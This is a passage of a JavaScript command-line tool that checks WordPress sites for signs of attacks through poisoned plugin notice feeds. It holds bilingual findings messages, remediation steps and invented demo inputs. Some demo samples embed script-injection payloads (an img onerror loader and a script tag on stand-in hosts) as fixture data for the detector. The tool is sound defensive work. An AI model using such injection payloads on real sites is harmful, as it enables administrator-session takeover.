      'plugin.hidden': ['{n} active plugin(s) in the database are missing from your plugin list: {slugs}', 'The plugin list and the active_plugins option should match. A plugin that is active but not listed can be a list you cut short — or a plugin that hides itself, which is what the fake plugins in these attacks did.', 'Look for these folders in wp-content/plugins/. If you do not recognise one, treat the site as broken into.'],
      'plugins.none': ['None of the {n} plugins listed is one of the affected notice-feed plugins', 'Checked against the 9 plugins named in the ExtendThemes and Popup Maker incidents (snapshot 2026-12-15).', 'Other plugins also show remote notices; the options check below looks at what any of them cached.'],
      'fake.plugin': ['"{name}" ({slug}) is installed: this is the fake plugin from the attack', 'It was installed by the poisoned notice through an administrator\'s session. It is not a real plugin.', 'Treat the site as broken into. Follow the plan below before deleting it.'],
      'fake.active': ['"{name}" ({slug}) is active in the database but not in your plugin list', 'This is the fake plugin from the attack, and it is hidden from the list.', 'Treat the site as broken into. Follow the plan below.'],
      'trace.hd': ['Option {option}: the hidden-admin credential store from the ExtendThemes attack', 'Published indicator: a non-autoloaded option named _wp_ + 6 hexadecimal characters + _hd that stores a password in plain text.', 'Treat the site as broken into. Note its value privately, then delete it during the cleanup.'],
      'trace.xjox': ['Option {option}: published indicator of the Popup Maker attack', 'Options named xjox_ + 6 hexadecimal characters + _cfg were reported on compromised sites.', 'Treat the site as broken into.'],
      'opt.ioc': ['{option} contains {iocs}', 'These strings were published as indicators of the December 2026 notice-feed attacks. Seen: {sample}', 'Treat the site as broken into. Do not open wp-admin as an administrator; follow the plan below.'],
      'notice.script': ['The cached notice of {plugin} ({option}) carries a script', 'Hosts in it: {hosts}. Seen: {sample}', 'Delete this transient from outside the dashboard and treat the site as broken into until the checks below are clean.'],
      'notice.cached': ['{plugin} has a cached notice ({option}, {bytes} bytes) and no script in it', 'This is the copy the dashboard shows. It looks harmless now; the feed can change.', 'Delete it after updating, so the dashboard asks again from a fixed version.'],
      'notice.generic': ['{option} looks like a cached notice and carries a script', 'A plugin cached this from somewhere and the dashboard may show it. Hosts: {hosts}. Seen: {sample}', 'Find which plugin owns it (the name usually says), delete the transient from outside the dashboard, and run the checks below.'],
      'opt.script': ['{option} contains script-like code', 'Hosts: {hosts}. Seen: {sample}. Some plugins store scripts on purpose (tracking codes, custom HTML); others never should.', 'If you do not know why this option holds code, check which plugin writes it.'],
      'opt.scriptstore': ['{option} holds code on purpose (snippets, widgets or the customizer)', 'Hosts: {hosts}.', 'Make sure every address there is one you added.'],
      'opts.clean': ['{n} options read: no indicator, no poisoned notice', 'No published indicator, no hidden-admin credential option and no cached notice with a script.', 'Nothing to do here.'],
      'input.empty': ['Nothing to read', 'Paste a plugin list and/or the options table (see "Where do I get these?").', ''],
      'input.noopts': ['Read {n} plugins, no options', 'Add the options table to look for cached notices and the traces the attackers left in the database.', ''],
      'input.noplugins': ['Read {n} options, no plugin list', 'Add the plugin list (with versions) to know whether you run an affected version.', ''],
      'step.noadmin': 'Do not open wp-admin as an administrator until the steps below are done: every dashboard visit can run the script again. Close open dashboard tabs. Work from your host\'s terminal (WP-CLI), file manager and phpMyAdmin.',
      'step.contain': 'Stop the feed: update the affected plugins, or deactivate the closed ones, without loading plugins or themes.',
      'step.purge': 'Delete the cached notices, then flush the object cache (a cache plugin or Redis may keep its own copy).',
      'step.investigate': 'Look for the attackers\' accounts and options with direct database queries. Do not trust the Users screen or wp user list: the attack\'s must-use plugin hides users from both, and --skip-plugins still loads must-use plugins.',
      'step.clean': 'Remove the accounts you do not recognise, the fake plugin folder, unknown files in wp-content/mu-plugins/ and the credential option. Updating the plugin does not remove any of these. For a full sweep of files and hiding places, use Polizón (experiment 115).',
      'step.rotate': 'Change every administrator password and shuffle the salts in wp-config.php: new salts make every existing login cookie invalid, including the hidden admin\'s.',
      'step.wider': 'Assume the attacker\'s plugin could read files: rotate the database password and any API keys in wp-config.php or in plugin settings (Derrame, experiment 104, lists them).',
      'step.noadmin2': 'Update before anyone opens the dashboard again. If an administrator opened wp-admin while the old version was active during the attack window, run the checks below as if the site were broken into.',
      'step.update': 'Update from outside the dashboard (no plugins or themes loaded):',
      'step.closed': '{names}: closed on WordPress.org, so no update will appear. Put the must-use plugin below in wp-content/mu-plugins/ to stop the feed, then get the fixed version from the vendor or replace the plugin.',
      'step.quickcheck': 'Quick checks, read-only, straight from the database:',
      'step.ifsigns': 'If an administrator you do not recognise, an option like _wp_xxxxxx_hd or a folder like wp-object-cache-ext or wp-uploads-manager shows up, paste the results here again and follow the "broken into" plan.',
      'step.reviewchecks': 'Review the CHECK items above. When unsure, run the read-only checks:',
      'step.ok': 'Nothing to do for these incidents. Keep plugins updated from outside the dashboard when an advisory says the dashboard itself is the risk.',
      mu: 'Must-use plugin that blocks the feeds (save as wp-content/mu-plugins/block-notice-feeds.php)',
      muwhy: 'It stops WordPress from contacting these hosts at all, which can also switch off features that need them (licences, AI, templates). Delete the file once the plugins are fixed or removed.'
    },
    es: {
      verdict: { compromised: 'Hay rastros del ataque en tu base de datos: trata el sitio como intervenido', exposed: 'Usas un plugin cuyo canal de avisos fue envenenado: actualízalo ahora desde fuera del escritorio', check: 'Nada concluyente, pero hay cosas que revisar', ok: 'Ningún plugin afectado ni aviso envenenado', empty: 'Todavía no hay nada que leer' },
      level: { fix: 'ARREGLAR', check: 'REVISAR', info: 'INFO', ok: 'OK' },
      'plugin.affected': ['{name} {version} muestra avisos que descarga del servidor de su fabricante, y ese canal fue envenenado', 'Las versiones {min}…{max} están afectadas. Cuando un administrador abre el escritorio, el aviso puede ejecutar el script del atacante con los permisos del administrador: administradores ocultos nuevos, un plugin falso instalado. Abrir wp-admin para actualizar es justo lo que lo dispara.', 'Actualiza a {fixed} o superior desde fuera del escritorio (el comando está en el plan de abajo) y luego borra el aviso guardado.'],
      'plugin.affected.closed': ['{name} {version} está afectado y está cerrado en WordPress.org desde el {closed}', 'Las versiones hasta la {max} muestran los avisos remotos del fabricante sin escaparlos; el canal se envenenó entre el 5 y el 7 de diciembre de 2026. Como el plugin está cerrado, tu escritorio no ofrecerá la actualización.', 'No abras wp-admin como administrador hasta bloquear el canal: usa el plugin obligatorio (must-use) de abajo, borra el aviso guardado y consigue la versión {fixed} o superior con el fabricante (o desactiva el plugin si puedes prescindir de él).'],
      'plugin.fixed': ['{name} {version} ya pasó las versiones afectadas', 'La corrección del canal de avisos está en la {fixed}.', 'Nada que hacer con el canal. Si abriste wp-admin con una versión antigua durante el ataque, igual haz las revisiones rápidas.'],
      'plugin.fixed.closed': ['{name} {version} tiene la corrección, pero el plugin está cerrado en WordPress.org desde el {closed}', 'Un plugin cerrado no recibe actualizaciones de WordPress.org hasta que lo reabran. La corrección del canal está en la {fixed}.', 'Déjalo así o reemplázalo; mientras tanto, el plugin obligatorio de abajo le impide conectarse al servidor del fabricante.'],
      'plugin.old': ['{name} {version} es anterior al rango afectado', 'Las versiones anteriores a la {min} siguen descargando los avisos remotos, pero eliminan este script (según lo publicado por Wordfence). Aun así es muy antigua.', 'Actualiza a {fixed} o superior desde fuera del escritorio.'],
      'plugin.noversion': ['{name} está instalado, pero la lista no trae la versión', 'Sin versión no se puede saber si está afectado (hasta la {max}; corregido en la {fixed}).', 'Vuelve a pegar la lista con versiones: wp plugin list --fields=name,status,version'],
      'plugin.activedb': ['{name} está activo según la base de datos (active_plugins), versión desconocida', 'Afectadas: hasta la {max}; corregido en la {fixed}.', 'Pega la lista de plugins con versiones para saberlo.'],
      'plugin.hidden': ['{n} plugin(s) activos en la base de datos no aparecen en tu lista de plugins: {slugs}', 'La lista de plugins y la opción active_plugins deberían coincidir. Un plugin activo que no aparece puede ser una lista que cortaste… o un plugin que se esconde, como hacían los plugins falsos de estos ataques.', 'Busca esas carpetas en wp-content/plugins/. Si no reconoces alguna, trata el sitio como intervenido.'],
      'plugins.none': ['Ninguno de los {n} plugins de la lista es uno de los plugins de avisos afectados', 'Comparados con los 9 plugins nombrados en los incidentes de ExtendThemes y Popup Maker (datos al 15-12-2026).', 'Otros plugins también muestran avisos remotos; la revisión de opciones de abajo mira lo que cualquiera de ellos guardó.'],
      'fake.plugin': ['«{name}» ({slug}) está instalado: es el plugin falso del ataque', 'Lo instaló el aviso envenenado usando la sesión de un administrador. No es un plugin real.', 'Trata el sitio como intervenido. Sigue el plan de abajo antes de borrarlo.'],
      'fake.active': ['«{name}» ({slug}) está activo en la base de datos pero no en tu lista de plugins', 'Es el plugin falso del ataque, y se esconde de la lista.', 'Trata el sitio como intervenido. Sigue el plan de abajo.'],
      'trace.hd': ['Opción {option}: el almacén de credenciales del administrador oculto del ataque a ExtendThemes', 'Indicador publicado: una opción sin carga automática llamada _wp_ + 6 caracteres hexadecimales + _hd que guarda una contraseña en texto plano.', 'Trata el sitio como intervenido. Anota su valor en privado y bórrala durante la limpieza.'],
      'trace.xjox': ['Opción {option}: indicador publicado del ataque a Popup Maker', 'Se encontraron opciones llamadas xjox_ + 6 caracteres hexadecimales + _cfg en sitios intervenidos.', 'Trata el sitio como intervenido.'],
      'opt.ioc': ['{option} contiene {iocs}', 'Estas cadenas se publicaron como indicadores de los ataques a los canales de avisos de diciembre de 2026. Visto: {sample}', 'Trata el sitio como intervenido. No abras wp-admin como administrador; sigue el plan de abajo.'],
      'notice.script': ['El aviso guardado de {plugin} ({option}) trae un script', 'Direcciones: {hosts}. Visto: {sample}', 'Borra este transient desde fuera del escritorio y trata el sitio como intervenido hasta que las revisiones de abajo salgan limpias.'],
      'notice.cached': ['{plugin} tiene un aviso guardado ({option}, {bytes} bytes) sin scripts', 'Es la copia que muestra el escritorio. Hoy parece inofensiva; el canal puede cambiar.', 'Bórralo después de actualizar, para que el escritorio lo pida de nuevo a una versión corregida.'],
      'notice.generic': ['{option} parece un aviso guardado y trae un script', 'Algún plugin lo descargó y el escritorio puede mostrarlo. Direcciones: {hosts}. Visto: {sample}', 'Averigua de qué plugin es (el nombre suele decirlo), borra el transient desde fuera del escritorio y haz las revisiones de abajo.'],
      'opt.script': ['{option} contiene algo parecido a código de script', 'Direcciones: {hosts}. Visto: {sample}. Algunos plugins guardan scripts a propósito (códigos de seguimiento, HTML propio); otros nunca deberían.', 'Si no sabes por qué esta opción guarda código, revisa qué plugin la escribe.'],
      'opt.scriptstore': ['{option} guarda código a propósito (fragmentos, widgets o el personalizador)', 'Direcciones: {hosts}.', 'Comprueba que cada dirección la pusiste tú.'],
      'opts.clean': ['{n} opciones leídas: ningún indicador ni aviso envenenado', 'Ningún indicador publicado, ninguna opción de credenciales de administrador oculto y ningún aviso guardado con scripts.', 'Nada que hacer aquí.'],
      'input.empty': ['Nada que leer', 'Pega una lista de plugins y/o la tabla de opciones (mira «¿De dónde saco esto?»).', ''],
      'input.noopts': ['Leí {n} plugins y ninguna opción', 'Agrega la tabla de opciones para buscar avisos guardados y los rastros que los atacantes dejaron en la base de datos.', ''],
      'input.noplugins': ['Leí {n} opciones y ninguna lista de plugins', 'Agrega la lista de plugins (con versiones) para saber si usas una versión afectada.', ''],
      'step.noadmin': 'No abras wp-admin como administrador hasta terminar estos pasos: cada visita al escritorio puede ejecutar el script otra vez. Cierra las pestañas del escritorio. Trabaja desde la terminal de tu hosting (WP-CLI), el administrador de archivos y phpMyAdmin.',
      'step.contain': 'Corta el canal: actualiza los plugins afectados, o desactiva los cerrados, sin cargar plugins ni temas.',
      'step.purge': 'Borra los avisos guardados y vacía la caché de objetos (un plugin de caché o Redis puede tener su propia copia).',
      'step.investigate': 'Busca las cuentas y opciones de los atacantes con consultas directas a la base de datos. No confíes en la pantalla de Usuarios ni en wp user list: el plugin obligatorio del ataque esconde usuarios de ambos, y --skip-plugins igual carga los plugins obligatorios.',
      'step.clean': 'Elimina las cuentas que no reconozcas, la carpeta del plugin falso, los archivos desconocidos de wp-content/mu-plugins/ y la opción con credenciales. Actualizar el plugin no elimina nada de esto. Para un barrido completo de archivos y escondites, usa Polizón (experimento 115).',
      'step.rotate': 'Cambia la contraseña de cada administrador y renueva las salts de wp-config.php: las salts nuevas invalidan todas las cookies de sesión existentes, incluida la del administrador oculto.',
      'step.wider': 'Supón que el plugin del atacante pudo leer archivos: cambia la contraseña de la base de datos y las claves de API de wp-config.php o de los ajustes de plugins (Derrame, experimento 104, las lista).',
      'step.noadmin2': 'Actualiza antes de que alguien vuelva a abrir el escritorio. Si un administrador abrió wp-admin con la versión antigua activa durante el ataque, haz las revisiones de abajo como si el sitio estuviera intervenido.',
      'step.update': 'Actualiza desde fuera del escritorio (sin cargar plugins ni temas):',
      'step.closed': '{names}: cerrado en WordPress.org, así que no aparecerá ninguna actualización. Pon el plugin obligatorio de abajo en wp-content/mu-plugins/ para cortar el canal y luego consigue la versión corregida con el fabricante o reemplaza el plugin.',
      'step.quickcheck': 'Revisiones rápidas, solo lectura, directo en la base de datos:',
      'step.ifsigns': 'Si aparece un administrador que no reconoces, una opción como _wp_xxxxxx_hd o una carpeta como wp-object-cache-ext o wp-uploads-manager, pega aquí los resultados y sigue el plan de «intervenido».',
      'step.reviewchecks': 'Revisa los puntos REVISAR de arriba. Si tienes dudas, haz las revisiones de solo lectura:',
      'step.ok': 'Nada que hacer por estos incidentes. Cuando un aviso de seguridad diga que el propio escritorio es el riesgo, actualiza los plugins desde fuera de él.',
      mu: 'Plugin obligatorio (must-use) que bloquea los canales (guárdalo como wp-content/mu-plugins/block-notice-feeds.php)',
      muwhy: 'Impide que WordPress se conecte a esas direcciones, lo que también puede apagar funciones que las necesitan (licencias, IA, plantillas). Borra el archivo cuando los plugins estén corregidos o eliminados.'
    }
  };
  function text(f, lang) {
    var m = (MSG[lang] || MSG.en)[f.key] || MSG.en[f.key];
    if (!m) return { title: f.key, why: '', fix: '' };
    return { title: fill(m[0], f.vars), why: fill(m[1], f.vars), fix: fill(m[2], f.vars) };
  }
  function stepText(st, lang) { var m = (MSG[lang] || MSG.en)[st.key]; return fill(m || st.key, st.vars || {}); }

  // ---------------------------------------------------------------- demos (invented, example.com only)
  var DEMOS = {
    exposed: [
      'name\tstatus\tupdate\tversion',
      'akismet\tactive\tnone\t5.5',
      'popup-maker\tactive\tavailable\t1.21.5',
      'woocommerce\tactive\tnone\t10.4.1',
      'kubio\tactive\tnone\t2.9.5',
      'wordpress-seo\tactive\tnone\t26.5'
    ].join('\n'),
    compromised: [
      'name,status,update,version',
      'kubio,active,none,2.9.5',
      'contact-form-7,active,none,6.1.4',
      '',
      'option_name,option_value',
      'siteurl,https://shop.example.com',
      'active_plugins,"a:3:{i:0;s:19:""kubio/plugin.php"";i:1;s:36:""contact-form-7/wp-contact-form-7.php"";i:2;s:42:""wp-object-cache-ext/wp-object-cache-ext.php"";}"',
      '_transient_kubio_remote_notifications,"a:1:{i:0;a:2:{s:2:""id"";i:88002;s:7:""content"";s:96:""<p>New templates!<img src=x onerror=""var s=document.createElement(\'script\');s.src=\'https://cdn.example.net/l.js\'""></p>"";}}"',
      '_wp_3fa9c1_hd,"{""u"":""support"",""p"":""(redacted)""}"'
    ].join('\n'),
    sql: [
      '-- phpMyAdmin SQL Dump (invented sample)',
      'INSERT INTO `wpx_options` (`option_id`, `option_name`, `option_value`, `autoload`) VALUES',
      "(1, 'siteurl', 'https://example.com', 'on'),",
      "(2, 'active_plugins', 'a:2:{i:0;s:27:\\\"popup-maker/popup-maker.php\\\";i:1;s:19:\\\"akismet/akismet.php\\\";}', 'on'),",
      "(310, '_transient_pum_plugin_notices', 'a:1:{i:0;a:2:{s:2:\\\"id\\\";i:491648;s:7:\\\"content\\\";s:61:\\\"<script src=\\\\\\\"https://static.example.org/n.js\\\\\\\"></script>\\\";}}', 'off'),",
      "(311, 'ihaf_insert_header', '<script async src=\\\"https://www.googletagmanager.com/gtag/js?id=G-EXAMPLE\\\"></script>', 'on');"
    ].join('\n'),
    clean: [
      'name\tstatus\tupdate\tversion',
      'akismet\tactive\tnone\t5.5',
      'popup-maker\tactive\tnone\t1.25.0',
      'woocommerce\tactive\tnone\t10.4.1',
      '',
      'option_name\toption_value',
      'siteurl\thttps://example.com',
      '_transient_pum_plugin_notices\ta:0:{}',
      'blogname\tExample Bakery'
    ].join('\n')
  };

  var COLLECT = [
    W + ' plugin list --fields=name,status,version --format=csv > plugins.csv',
    W + ' db query "SELECT option_name, option_value FROM $(' + W + ' db prefix)options" > options.tsv',
    '# or, without a terminal: phpMyAdmin > your database > the *_options table > Export > SQL'
  ];

  return {
    VERSION: VERSION, SNAPSHOT: SNAPSHOT, FEED_PLUGINS: FEED_PLUGINS, FAKE_PLUGINS: FAKE_PLUGINS, INCIDENTS: INCIDENTS, DEMOS: DEMOS, COLLECT: COLLECT, MSG: MSG,
    parseInput: parseInput, parseSqlOptions: parseSqlOptions, analyze: analyze, cmpVer: cmpVer, text: text, stepText: stepText, muPlugin: muPlugin, activeFromOption: activeFromOption
  };
});

// ---------------------------------------------------------------- CLI
if (typeof require !== 'undefined' && typeof module !== 'undefined' && require.main === module) {
  (function () {
    var P = module.exports, fs = require('fs');
    var args = process.argv.slice(2), files = [], lang = 'en', json = false, demo = null, mu = null;
    for (var i = 0; i < args.length; i++) {
      var a = args[i];
      if (a === '--lang') lang = args[++i] === 'es' ? 'es' : 'en';
      else if (a === '--json') json = true;
      else if (a === '--demo') demo = args[++i] || 'exposed';
      else if (a === '--mu-plugin') mu = args[++i];
      else if (a === '--collect') { console.log(P.COLLECT.join('\n')); process.exit(0); }
      else if (a === '-h' || a === '--help') {
        console.log('Pregonero ' + P.VERSION + ' — did a plugin\'s dashboard notice feed bring an attacker into your WordPress?\n\n' +
          'Usage: node pregonero.js [plugins.csv] [options.tsv|dump.sql] [--lang es] [--json] [--mu-plugin file.php]\n' +
          '       node pregonero.js --collect      # print the read-only commands that produce the input\n' +
          '       node pregonero.js --demo exposed|compromised|sql|clean\n' +
          '       cat plugins.csv options.tsv | node pregonero.js -\n\nExit codes: 0 nothing found, 1 something to fix or check, 2 bad input.');
        process.exit(0);
      } else files.push(a);
    }
    var input;
    try {
      if (demo) { input = P.DEMOS[demo]; if (!input) throw new Error('unknown demo: ' + demo); }
      else if (!files.length || (files.length === 1 && files[0] === '-')) input = fs.readFileSync(0, 'utf8');
      else input = files.map(function (f) { return fs.readFileSync(f, 'utf8'); }).join('\n\n');
    } catch (e) { console.error('pregonero: ' + e.message); process.exit(2); }
    var r = P.analyze(input);
    if (mu && r.muPlugin) fs.writeFileSync(mu, r.muPlugin);
    if (json) { console.log(JSON.stringify(r, null, 2)); process.exit(r.verdict === 'ok' ? 0 : r.verdict === 'empty' ? 2 : 1); }
    var M = P.MSG[lang], out = [];
    var wrap = function (s, ind) { var words = s.split(' '), lines = [], cur = ''; words.forEach(function (w) { if ((cur + ' ' + w).trim().length > 84 - ind) { lines.push(cur); cur = w; } else cur = (cur + ' ' + w).trim(); }); if (cur) lines.push(cur); return lines.map(function (l) { return ' '.repeat(ind) + l; }).join('\n'); };
    out.push('Pregonero ' + P.VERSION + '  ·  ' + (demo ? 'demo: ' + demo : files.join(', ') || 'stdin') + '  ·  read ' + r.counts.plugins + ' plugins, ' + r.counts.options + ' options');
    out.push('');
    out.push('>> ' + M.verdict[r.verdict]);
    out.push('');
    r.findings.forEach(function (f) {
      var t = P.text(f, lang), tag = ('[' + M.level[f.level] + ']' + '          ').slice(0, 11);
      out.push(tag + t.title);
      if (t.why) out.push(wrap(t.why, 11));
      if (t.fix && f.level !== 'ok') out.push(wrap('→ ' + t.fix, 11));
    });
    if (r.steps.length) {
      out.push(''); out.push(lang === 'es' ? '>> Qué hacer, en orden' : '>> What to do, in order');
      r.steps.forEach(function (st, k) {
        out.push(wrap((k + 1) + '. ' + P.stepText(st, lang), 3).replace(/^ {3}/, '   '));
        (st.cmds || []).forEach(function (c) { out.push('      $ ' + c); });
      });
    }
    if (r.muPlugin) {
      out.push(''); out.push('>> ' + M.mu); out.push(wrap(M.muwhy, 3));
      out.push(mu ? '   (written to ' + mu + ')' : r.muPlugin.split('\n').map(function (l) { return '   ' + l; }).join('\n'));
    }
    console.log(out.join('\n'));
    process.exit(r.verdict === 'ok' ? 0 : r.verdict === 'empty' ? 2 : 1);
  })();
}
